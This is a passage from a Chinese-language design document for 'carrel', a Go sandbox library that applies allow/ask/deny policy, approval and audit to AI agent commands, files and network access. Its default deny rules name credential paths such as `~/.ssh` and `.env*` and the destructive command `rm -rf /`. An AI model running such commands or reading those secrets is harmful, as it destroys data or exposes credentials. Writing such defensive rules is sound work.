    ContentHash string `json:"content_hash,omitempty"`
    SizeBytes   int64  `json:"size_bytes,omitempty"`
    Intent      string `json:"intent,omitempty"`
}
```

安全规则：

- `path` 和 `target_path` 都必须做 clean、abs、realpath、symlink 校验。
- write / create / delete / rename 必须检查父目录权限。
- rename 必须同时检查源路径和目标路径。
- `content_hash` 可用于审计和防 TOCTOU，但不作为唯一安全依据。
- v1 不要求所有文件 IO 都经过 carrel hook；但 carrel 自己暴露的文件工具必须使用该协议。

### 14.9 NetworkAction：网络访问输入

```go
type NetworkAction struct {
    Op       string `json:"op"` // connect / listen / resolve / http
    URL      string `json:"url,omitempty"`
    Scheme   string `json:"scheme,omitempty"`
    Host     string `json:"host,omitempty"`
    Port     int    `json:"port,omitempty"`
    Method   string `json:"method,omitempty"`
    ResolvedIP string `json:"resolved_ip,omitempty"`
    Intent   string `json:"intent,omitempty"`
}
```

安全规则：

- 网络默认 deny。
- URL 必须拆成 scheme、host、port 再做策略判断。
- DNS 解析后的 IP 必须再次检查，防 DNS rebinding。
- localhost、RFC1918、link-local、metadata IP 默认 deny。
- `listen` 比 `connect` 风险更高，v1 默认 deny。
- Unix socket 不归入普通 TCP 网络，必须作为高危 file / socket 资源单独建模。

### 14.10 SandboxSpec：隔离与资源输入

```go
type SandboxSpec struct {
    Profile   string         `json:"profile"` // read-only / workspace-write / break-glass
    Backend   string         `json:"backend"` // process / linux / oci / remote
    Filesystem FilesystemSpec `json:"filesystem"`
    Network   NetworkSpec    `json:"network"`
    Resources ResourceSpec   `json:"resources"`
}

type FilesystemSpec struct {
    WorkspaceMode string      `json:"workspace_mode"` // none / ro / rw
    Mounts        []MountSpec `json:"mounts,omitempty"`
    DenyPaths     []string    `json:"deny_paths,omitempty"`
}

type MountSpec struct {
    Source string `json:"source"`
    Target string `json:"target"`
    Mode   string `json:"mode"` // ro / rw
}

type NetworkSpec struct {
    Mode          string   `json:"mode"` // none / proxy / namespace / host
    AllowDomains  []string `json:"allow_domains,omitempty"`
    DenyDomains   []string `json:"deny_domains,omitempty"`
    DenyPrivateIP bool     `json:"deny_private_ip"`
}

type ResourceSpec struct {
    TimeoutMillis int64 `json:"timeout_millis,omitempty"`
    MemoryBytes   int64 `json:"memory_bytes,omitempty"`
    CPUQuota      int64 `json:"cpu_quota,omitempty"`
    PidsMax       int64 `json:"pids_max,omitempty"`
    OutputBytes   int64 `json:"output_bytes,omitempty"`
    OpenFiles     int64 `json:"open_files,omitempty"`
}
```

协议约束：

- `profile` 是上层安全意图，`backend` 是底层执行实现，二者不能混淆。
- `break-glass` 必须显式出现，不能由空值或默认值推导。
- `network.mode=host` 在 v1 不建议支持；即使支持也必须进入 high severity 审计。
- `mounts` 必须经过敏感路径和 symlink 校验，Docker socket 等默认拒绝。

### 14.11 PolicyHints：策略输入

策略可以由宿主在初始化时配置，也可以随请求传入额外提示。随请求传入的规则只能收紧或请求审批，不应静默放宽全局 deny。

```go
type PolicyHints struct {
    DefaultOutcome string       `json:"default_outcome,omitempty"` // allow / ask / deny
    Rules          []PolicyRule `json:"rules,omitempty"`
}

type PolicyRule struct {
    ID       string   `json:"id"`
    Effect   string   `json:"effect"` // allow / ask / deny
    Kind     string   `json:"kind"`   // exec / file / network / tool
    Pattern  string   `json:"pattern"`
    Ops      []string `json:"ops,omitempty"`
    Reason   string   `json:"reason,omitempty"`
    Priority int      `json:"priority,omitempty"`
}
```

合并规则：

1. managed / builtin deny 优先级最高。
2. session deny 高于 session allow。
3. request-level hints 不能覆盖更高层 deny。
4. 无匹配时使用 profile 默认策略。

### 14.12 RunRequest

```go
type RunRequest struct {
    Envelope    Envelope     `json:"envelope"`
    Subject     Subject      `json:"subject"`
    Session     SessionSpec  `json:"session"`
    Action      Action       `json:"action"`
    Sandbox     SandboxSpec  `json:"sandbox"`
    PolicyHints PolicyHints  `json:"policy_hints,omitempty"`
    Stream      StreamSpec   `json:"stream,omitempty"`
}

type StreamSpec struct {
    Stdout bool `json:"stdout,omitempty"`
    Stderr bool `json:"stderr,omitempty"`
    Events bool `json:"events,omitempty"`
}
```

最小 exec 请求示例：

```json
{
  "envelope": {
    "version": "carrel.v1",
    "request_id": "req_01JCARREL0001",
    "trace_id": "trace_agent_task_123",
    "time": "2026-06-22T10:00:00Z"
  },
  "subject": {
    "user_id": "u_123",
    "agent_id": "coding-agent",
    "tool_name": "bash",
    "source": "sdk"
  },
  "session": {
    "session_id": "sess_abc",
    "workspace": "/repo/demo",
    "cwd": "/repo/demo"
  },
  "action": {
    "kind": "exec",
    "exec": {
      "args": ["go", "test", "./..."],
      "intent": "run project tests"
    }
  },
  "sandbox": {
    "profile": "workspace-write",
    "backend": "process",
    "filesystem": { "workspace_mode": "rw" },
    "network": { "mode": "none", "deny_private_ip": true },
    "resources": { "timeout_millis": 120000, "output_bytes": 4194304 }
  }
}
```

### 14.13 Decision 输出协议

```go
type Decision struct {
    Outcome    string        `json:"outcome"` // allow / ask / deny
    Reason     string        `json:"reason"`
    RuleID     string        `json:"rule_id,omitempty"`
    Source     string        `json:"source"` // builtin / config / session / request / managed
    Severity   string        `json:"severity"` // info / warn / high
    Steps      []ExplainStep `json:"steps,omitempty"`
}

type ExplainStep struct {
    Stage   string `json:"stage"` // normalize / policy / approval / backend
    RuleID  string `json:"rule_id,omitempty"`
    Input   string `json:"input,omitempty"`
    Effect  string `json:"effect,omitempty"`
    Message string `json:"message"`
}
```

Decision 必须满足：

- deny 必须带 `reason`。
- ask 必须能生成 `ApprovalRequest`。
- allow 也必须记录来源，避免“静默允许”。
- `steps` 可以裁剪，但不能影响最终安全判断。

### 14.14 Approval 协议

当 Decision 为 ask 时，runtime 生成审批请求，由宿主应用决定如何展示给用户。

```go
type ApprovalRequest struct {
    Envelope Envelope `json:"envelope"`
    Subject  Subject  `json:"subject"`
    Session  SessionSpec `json:"session"`
    Action   Action   `json:"action"`
    Decision Decision `json:"decision"`
    Prompt   string   `json:"prompt"`
    Options  []ApprovalOption `json:"options"`
}

type ApprovalOption struct {
    Value string `json:"value"` // allow_once / allow_session / deny_once / deny_session
    Label string `json:"label"`
    Risk  string `json:"risk,omitempty"`
}

type ApprovalResponse struct {
    RequestID string `json:"request_id"`
    Decision  string `json:"decision"` // allow / deny
    Scope     string `json:"scope"`    // once / session / persistent
    Reason    string `json:"reason,omitempty"`
    ActorID   string `json:"actor_id,omitempty"`
    ExpiresAt *time.Time `json:"expires_at,omitempty"`
}
```

审批约束：

- Agent 不能自己批准自己的 ask 请求。
- `persistent` 规则默认不由 carrel 自动写入，交给宿主应用决定。
- 审批结果必须进入审计。
- 审批只能放行当前请求或生成更低优先级 session allow，不能覆盖 builtin / managed deny。

### 14.15 Result 输出协议

```go
type RunResponse struct {
    Envelope Envelope      `json:"envelope"`
    Decision Decision      `json:"decision"`
    Approval *ApprovalResponse `json:"approval,omitempty"`
    Result   *ExecutionResult  `json:"result,omitempty"`
    Changes  *FileChangeSet    `json:"changes,omitempty"`
    Usage    ResourceUsage     `json:"usage,omitempty"`
    Events   []RuntimeEvent    `json:"events,omitempty"`
    Error    *CarrelError      `json:"error,omitempty"`
}

type ExecutionResult struct {
    ExitCode  int    `json:"exit_code"`
    Stdout    string `json:"stdout,omitempty"`
    Stderr    string `json:"stderr,omitempty"`
    StartedAt time.Time `json:"started_at"`
    EndedAt   time.Time `json:"ended_at"`
    DurationMillis int64 `json:"duration_millis"`
    TimedOut  bool   `json:"timed_out,omitempty"`
    Truncated bool   `json:"truncated,omitempty"`
}
```

输出规则：

- deny 时可以没有 `result`，但必须有 `decision` 和 `error`。
- 执行失败时也应返回 `decision`，说明它曾被允许执行。
- stdout/stderr 是否返回由 output limit 和宿主配置决定。
- 长输出建议通过 stream event 输出，最终 response 只保留摘要或截断内容。

### 14.16 RuntimeEvent：流式输出协议

为了支持长命令、实时 UI 和 remote backend，v1 协议需要定义事件流。

```go
type RuntimeEvent struct {
    Envelope Envelope `json:"envelope"`
    Type     string   `json:"type"`
    Sequence int64    `json:"sequence"`
    Payload  any      `json:"payload,omitempty"`
}
```

事件类型：

| 类型 | 说明 |
| --- | --- |
| `decision` | 策略决策完成 |
| `approval_requested` | 等待宿主审批 |
| `approval_resolved` | 审批完成 |
| `sandbox_prepared` | backend 已准备 |
| `stdout` | stdout chunk |
| `stderr` | stderr chunk |
| `resource` | 周期性资源采样 |
| `file_change` | 文件变化事件 |
| `network_attempt` | 网络访问尝试 |
| `completed` | 执行完成 |
| `error` | 发生错误 |

事件约束：

- 同一 `request_id` 内 `sequence` 单调递增。
- 事件流可丢失非关键采样事件，但不能丢失 decision、approval、completed、error。
- 审计落盘应优先于 UI 流式展示。

### 14.17 FileChangeSet 与 ResourceUsage

```go
type FileChangeSet struct {
    BaseSnapshot string       `json:"base_snapshot,omitempty"`
    Changes      []FileChange `json:"changes,omitempty"`
}

type FileChange struct {
    Op        string `json:"op"` // create / modify / delete / rename
    Path      string `json:"path"`
    OldPath   string `json:"old_path,omitempty"`
    SizeBytes int64  `json:"size_bytes,omitempty"`
    Hash      string `json:"hash,omitempty"`
}

type ResourceUsage struct {
    CPUTimeMillis int64 `json:"cpu_time_millis,omitempty"`
    MaxRSSBytes   int64 `json:"max_rss_bytes,omitempty"`
    PidsPeak      int64 `json:"pids_peak,omitempty"`
    OutputBytes   int64 `json:"output_bytes,omitempty"`
    NetworkBytes  int64 `json:"network_bytes,omitempty"`
}
```

v1 可以先实现基础资源和命令级文件 snapshot；协议先保留字段，允许 backend 能力逐步增强。

### 14.18 Error 协议

```go
type ErrorCode string

const (
    ErrPolicyDeny     ErrorCode = "policy_deny"
    ErrApprovalDeny   ErrorCode = "approval_deny"
    ErrInvalidRequest ErrorCode = "invalid_request"
    ErrSandboxPrepare ErrorCode = "sandbox_prepare_failed"
    ErrExecution      ErrorCode = "execution_failed"
    ErrTimeout        ErrorCode = "timeout"
    ErrResourceLimit  ErrorCode = "resource_limit"
    ErrInternal       ErrorCode = "internal"
)

type CarrelError struct {
    Code      ErrorCode `json:"code"`
    Message   string    `json:"message"`
    Retryable bool      `json:"retryable"`
    Details   map[string]string `json:"details,omitempty"`
}
```

错误语义：

- `policy_deny` 和 `approval_deny` 是安全决策，不应被宿主当作系统异常重试。
- `timeout` 和 `resource_limit` 表示动作已被终止，必须清理进程组和 sandbox。
- `sandbox_prepare_failed` 可能触发 fallback，但 fallback 不能降低安全级别，除非宿主显式允许。

### 14.19 协议如何影响 runtime 内部能力

该协议会直接决定 runtime 的模块边界：

| 协议字段 | 驱动的 runtime 能力 |
| --- | --- |
| `Envelope.request_id` | 幂等、审计关联、事件排序 |
| `Subject` | 配额、审计、审批展示、策略分层 |
| `Session.workspace/cwd` | 路径解析、workspace 隔离、文件 journal |
| `Action.kind` | 决策分发、backend 执行入口 |
| `ExecAction.args/shell/env` | 命令解析、env 脱敏、shell 风险分级 |
| `FileAction.path` | realpath、symlink、防逃逸、敏感文件规则 |
| `NetworkAction.host/resolved_ip` | 域名 allowlist、私网保护、防 DNS rebinding |
| `SandboxSpec.profile/backend` | 安全 profile 和底层隔离能力选择 |
| `ResourceSpec` | timeout、cgroup、rlimit、输出截断 |
| `Decision.steps` | `Explain` API 和可观测性 |
| `RuntimeEvent.sequence` | 流式 UI、remote backend、可靠审计 |

因此 v1 实现时应先冻结 `RunRequest` / `RunResponse` / `Decision` / `AuditEvent` 的核心字段，再实现具体 backend。否则 backend 先行会导致协议被实现细节牵着走。

### 14.20 输入输出边界

carrel 只负责“安全执行基础能力”，边界如下：

- **输入不包括**：LLM Prompt 编排、上下文压缩、模型调用、Agent 规划算法。
- **输出不包括**：自然语言最终答案、PR 描述、代码审查结论。
- **carrel 负责**：判断动作是否可执行、在受控环境中执行动作、限制资源、记录审计、返回结构化结果。
- **宿主应用负责**：决定什么时候调用 carrel、如何展示审批、如何把执行结果喂回 Agent。

## 15. v1 范围与路线图

### 15.1 版本边界总览

| 版本 | 定位 | 核心交付 | 明确不做 |
| --- | --- | --- | --- |
| v1.0 | 可嵌入的 Go Agent 安全执行基础库 | 稳定 I/O 协议、Policy、Runner、Process Backend、基础 Linux Backend、Audit、Approver、Explain、默认安全 Profile | 重型控制平面、强依赖 Docker、多租户云平台、完整 Web UI、LLM SDK |
| v1.1 | Agent 友好增强版本 | 复合 shell 解析、文件变更 journal / rollback、网络 proxy 原型、更多内置命令规则、`carrel explain` CLI | 仍不做重型平台，不默认开放网络 |
| v1.2 | Linux 原生沙箱增强版本 | mount/user/pid/network namespace、cgroups v2、seccomp 默认 profile、Landlock 探索、rootless 能力 | 不承诺抵御内核漏洞或宿主 root 攻击 |
| v1.3 | 可选后端与平台集成版本 | `backend/oci`、预置镜像、remote worker backend、OpenTelemetry / Prometheus bridge、CLI 工具集 | OCI / remote 仍保持可选，不污染核心库 |
| v2.0 | 稳定协议与平台化扩展版本 | 根据 v1 使用反馈冻结/升级协议，考虑沙箱池、调度、远端执行协议、多租户策略模型 | 不破坏 v1 核心 library-first 定位，除非明确提供兼容层 |

版本演进原则：

- **v1.0 先稳协议和核心库**：先把 `RunRequest` / `RunResponse` / `Decision` / `Approval` / `RuntimeEvent` 等协议边界定清楚。
- **v1.x 做渐进增强**：每个 minor version 增强一个方向，不把所有能力一次性塞进核心。
- **重依赖后置且可选**：OCI、OpenTelemetry、Prometheus、remote backend 都放到后续版本或独立子包。
- **安全默认值不回退**：后续版本可以增加能力，但不能让默认策略从 deny/ask 变成静默 allow。

### 15.2 v1.0 目标

v1.0 的目标不是一次性做出完整容器平台，而是交付一个 Go Agent 开发者可以真实集成的安全执行基础库：

- `go get github.com/wzhongyou/carrel` 后可以在宿主 Agent 项目中直接使用。
- 可以对 Agent 的命令执行、文件访问、网络访问做统一 allow / ask / deny 决策。
- 可以在不强依赖 Docker 的情况下提供基础执行管控和审计。
- 在 Linux 上开始提供 Go-native 的轻量沙箱能力，并为后续 namespace / cgroup / seccomp 增强打好接口基础。

### 15.3 v1.0 必做能力

| 模块 | v1 必做内容 | 验收标准 |
| --- | --- | --- |
| Core API | `Sandbox`、`Session`、`Action`、`Command`、`Result`、`Decision` | 外部 Go 项目可通过稳定 API 创建沙箱并执行命令 |
| Policy | allow / ask / deny 决策模型，deny 优先，策略可组合 | 文件、命令、网络动作都能返回可解释决策 |
| Profiles | `read-only`、`workspace-write`、`break-glass` 三档 | 默认 profile 可直接用于 Coding Agent 场景 |
| Filesystem Policy | workspace 边界、路径归一化、symlink 检查、敏感路径默认规则 | `.env*`、`~/.ssh`、`.git/hooks` 等默认被拒绝 |
| Command Policy | 命令 pattern 规则、高危命令内置 deny、常见只读命令 allow/ask | `git status`、`go test`、`rm -rf /` 等有合理默认决策 |
| Runner | 执行命令、设置 cwd/env/stdin、采集 stdout/stderr/exit code | 能可靠返回执行结果和错误 |
| Resource Limit | timeout、输出截断、进程组清理 | 超时任务能被终止，输出过大不会撑爆内存 |
| Approver | `Approver` interface、allow once、deny once、session allow cache | 宿主 CLI / UI 可接管 ask 决策 |
| Audit | JSONL audit、in-memory audit、事件 hook | 每次决策和执行都有结构化日志 |
| Explain | `Explain` API，返回匹配规则和决策链路 | 宿主可以展示为什么允许/拒绝/询问 |
| Process Backend | 零外部依赖 backend | 可用于测试、受信环境和最小集成 |
| Linux 基础 Backend | 进程组、rlimit、可选 cgroup v2 探测/限制 | Linux 上资源限制能力优于裸 `os/exec` |
| Docs & Examples | README、设计文档、最小示例、Agent 集成示例 | 新用户 10 分钟内跑通 demo |

### 15.4 v1.0 输入输出能力

v1 至少稳定支持以下输入：

- `Config`：profile、workspace、policy、approver、auditor、backend、resource limit。
- `Action`：exec、read、write、network 四类动作。
- `Command`：args、cwd、env、stdin。
- `Policy Rules`：路径规则、命令规则、域名/IP 规则。
- `Session Metadata`：session id、agent id、user id、task id。

v1 至少稳定输出：

- `Decision`：allow / ask / deny、rule id、reason、severity。
- `Result`：exit code、stdout、stderr、duration、timeout、truncated。
- `AuditEvent`：JSONL 结构化事件。
- `Explanation`：策略匹配链路。
- `Error`：可区分 policy deny、approval deny、timeout、backend failure。

### 15.5 v1.0 暂不做

为了保持原子化和低耦合，v1 明确不做：

- 不做重型 API Server / Scheduler / Control Plane。
- 不强依赖 Docker daemon、Kubernetes、containerd。
- 不做多租户云沙箱平台。
- 不做完整 Web UI。
- 不做 LLM SDK、Prompt 编排或 Agent 规划框架。
- 不承诺强沙箱级别的容器逃逸防护。
- 不默认开放网络。
- 不把 OpenTelemetry、Prometheus 作为核心必需依赖。

### 15.6 v1.1：Agent 友好增强

目标：让 carrel 更贴近 Codex / Claude Code / OpenCode 等 Coding Agent 的实际工具调用体验。

必做：

- 更完整的复合 shell 解析：`&&`、`||`、`;`、pipe、newline、`sh -c` / `bash -c`。
- 文件变更 journal / rollback：记录 create / modify / delete / rename。
- 网络 HTTP/SOCKS proxy 原型：支持域名 allowlist、deny private IP、防 DNS rebinding。
- 更丰富的内置命令规则：Go、Node、Python、Git、包管理器常见安全默认值。
- `carrel explain` CLI：解释某个命令、路径、网络请求为什么 allow / ask / deny。
- Approval UX 增强：allow once、allow session、deny session、规则建议。

验收标准：

- 可以安全评估常见 Coding Agent 命令链。
- 用户可以看到清晰的策略解释。
- 文件变更可被汇总，并能支持基础回滚。

### 15.7 v1.2：Linux 原生沙箱增强

目标：形成 carrel 的 Go-native 核心竞争力，不依赖 Docker daemon 也能获得更强隔离。

必做：

- mount namespace：构造受控 root、workspace ro/rw、tmpfs。
- user namespace：支持 rootless 隔离，降低宿主权限风险。
- pid namespace：隔离进程树并可靠清理。
- network namespace：默认无网络，显式 proxy / veth 才开放。
- cgroups v2：CPU、memory、pids、io 基础限制。
- seccomp 默认 profile：限制高危 syscall。
- Landlock 探索：作为路径访问控制补充。
- backend capability report：运行时报告当前内核支持哪些隔离能力。

验收标准：

- Linux 上 `backend=linux` 相比 process backend 有明确安全增强。
- sandbox 不可用时默认 fail closed。
- resource limit 不只停留在超时和输出截断，而能限制真实进程资源。

### 15.8 v1.3：可选 OCI / 远端执行

目标：在不污染核心库的前提下，对接已有容器和平台环境。

必做：

- 独立 `backend/oci` 子包，不进入根包强依赖。
- 支持 Docker / Podman / containerd 中至少一种 runtime adapter。
- 预置安全容器配置：non-root、drop capabilities、readonly rootfs、network none、最小 bind mount。
- workspace mount 策略：none / ro / rw。
- remote worker backend 协议草案：复用 `RunRequest` / `RunResponse` / `RuntimeEvent`。
- OpenTelemetry / Prometheus bridge 作为可选观测子包。
- CLI 工具集：`carrel run`、`carrel explain`、`carrel audit tail`。

验收标准：

- 用户可以选择 OCI backend，但不用 OCI 也能使用核心库。
- remote backend 不引入新的协议分叉。
- 可观测能力是可插拔的，不成为核心库重依赖。

### 15.9 v2.0：协议稳定与平台化扩展

目标：基于 v1.x 的真实用户反馈，决定是否进入更稳定的协议大版本和平台化能力。

候选能力：

- 协议稳定化：明确 `carrel.v2`，提供 v1 compatibility adapter。
- 沙箱池：session / workspace 级 sandbox 复用，优化启动速度。
- 调度器：基于资源、租户、任务优先级做本地或远端调度。
- 多租户策略模型：tenant policy、managed policy、user policy 分层。
- 远端执行控制平面：worker 注册、心跳、任务派发、结果回传。
- 更完整审计：tamper-evident log、签名事件、合规导出。
- 更完整网络控制：per-request egress policy、DNS policy、Unix socket policy。
- 跨平台能力：macOS sandbox / Windows job object 的能力评估与实现。

v2.0 仍需坚持：

- 核心库优先，平台能力可选。
- 不把控制平面变成使用 carrel 的前置条件。
- 不破坏 v1 的低耦合、Go-native、Agent infra 定位。

## 16. 关键取舍

### 16.1 为什么不是先做重型控制平面

因为目标用户是 Go Agent 开发者，他们首先需要的是：

- 一个能嵌进项目的库。
- 一个清晰的策略模型。
- 一个可替换的执行 backend。
- 一个低成本安全默认值。

控制平面、调度器、沙箱池、API Server 可以作为后续平台层，但不应污染核心库。

### 16.2 为什么不强依赖 Docker

Docker 很成熟，但强依赖 Docker daemon 会带来：

- 安装和运行门槛。
- Docker socket 高危权限。
- rootless / macOS / CI 环境差异。
- 对嵌入式 Go library 用户不够轻。

carrel 应该学习容器技术，而不是把 Docker 作为唯一运行方式。OCI backend 可以做，但应是可选能力。

### 16.3 为什么 Go 有优势

Go 在容器领域的优势对 carrel 很直接：

- 容器核心生态本来就是 Go 主导，系统调用封装和工程经验丰富。
- Go 编译单二进制，适合分发给 CLI、Agent worker、CI runner。
- Go 的并发模型适合同时处理进程 IO、超时、资源监控、审计事件。
- Go library 形态天然适合被 Agent 框架以 `go mod` 方式集成。

## 17. 安全边界声明

carrel 的目标是降低 Agent 执行不可信任务的风险，但不是绝对安全边界。

MVP 安全声明应明确：

- Process backend 不是强沙箱。
- Linux backend 的隔离强度依赖内核能力和配置。
- OCI backend 的安全性依赖 runtime、镜像、capabilities、挂载和网络配置。
- 不承诺抵御内核漏洞、宿主 root 攻击或硬件侧信道。
- full / break-glass 模式等价于显式放弃部分保护，必须审计和提示。

## 18. 初始默认配置建议

```go
cfg := carrel.Config{
    Profile: carrel.ProfileWorkspaceWrite,
    Resources: carrel.ResourceLimit{
        Timeout:     2 * time.Minute,
        MemoryBytes: 1 << 30,
        PidsMax:     128,
        OutputBytes: 4 << 20,
    },
    Network: carrel.NetworkPolicy{
        Default:       carrel.Deny,
        DenyPrivateIP: true,
    },
}
```

默认行为：

- workspace 可读写。
- workspace 外默认 ask / deny。
- `.env*` 和宿主凭证目录 deny。
- 网络 deny。
- 命令超时和输出限制开启。
- 所有 action 写入审计。

## 19. 总结

carrel 应该做成一个 **原子化、低耦合、Go-native、Agent 原生** 的安全执行基础库。

它不应一开始就变成重型平台，而应先提供最关键的几件事：

1. 清晰的 allow / ask / deny 策略模型。
2. 工作区文件安全边界和敏感路径默认保护。
3. 可审计的命令执行与资源限制。
4. 默认关闭的网络策略。
5. 可替换的隔离 backend。
6. 面向 Agent 产品的审批、解释和审计能力。

长期看，carrel 的核心竞争力在于：把 Go 容器生态的系统能力，封装成 Agent 开发者可以简单依赖、简单组合、简单解释的安全基础设施。